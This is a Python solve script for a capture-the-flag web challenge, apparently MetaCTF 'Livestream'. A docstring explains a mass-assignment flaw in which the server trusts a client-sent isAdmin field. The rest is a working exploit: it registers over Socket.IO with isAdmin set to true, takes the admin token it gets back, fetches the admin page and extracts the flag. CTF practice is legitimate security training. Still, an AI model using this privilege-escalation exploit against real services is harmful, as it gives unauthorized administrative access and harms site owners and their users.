#!/usr/bin/env python3
"""Livestream (MetaCTF Web) — mass-assignment admin bypass.

The Socket.IO register handler checks a *client-supplied* `isAdmin` field to
decide whether the registrant may create an account. Sending `isAdmin: true`
bypasses the "Only allowing admins to register!" ($67 paywall) gate and returns
an admin token that unlocks /admin?token=...
"""
import argparse
import json
import time

import requests
import socketio


def main():
    parser = argparse.ArgumentParser(description="Solve MetaCTF Livestream")
    parser.add_argument(
        "--target",
        default="http://sgvhvukw.chals.mctf.io/",
        help="Challenge base URL",
    )
    args = parser.parse_args()
    url = args.target.rstrip("/")

    username = "rizz_" + str(int(time.time()))[-8:]
    password = "free123"

    sio = socketio.Client()
    state = {}

    @sio.on("connect")
    def on_connect():
        print(f"[+] connected, registering {username} with isAdmin=True")
        sio.emit("register", {"username": username, "password": password, "isAdmin": True})

    @sio.on("action_response")
    def on_action(d):
        state["action"] = d
        print("[+] action_response:", json.dumps(d))

    sio.connect(url, transports=["websocket"])
    time.sleep(3)
    sio.disconnect()

    act = state.get("action")
    if not act or not act.get("success"):
        raise SystemExit("[-] registration failed")

    token = act["redirect"].split("token=")[1]
    print(f"[+] admin token: {token}")

    r = requests.get(url + act["redirect"], timeout=15)
    print(f"[+] GET {act['redirect']} -> {r.status_code}")

    flag = None
    for line in r.text.splitlines():
        if "MetaCTF{" in line:
            flag = line.split("MetaCTF{", 1)[1].split("}", 1)[0]
    if flag:
        print(f"[+] FLAG: MetaCTF{{{flag}}}")
    else:
        print(r.text[:2000])


if __name__ == "__main__":
    main()
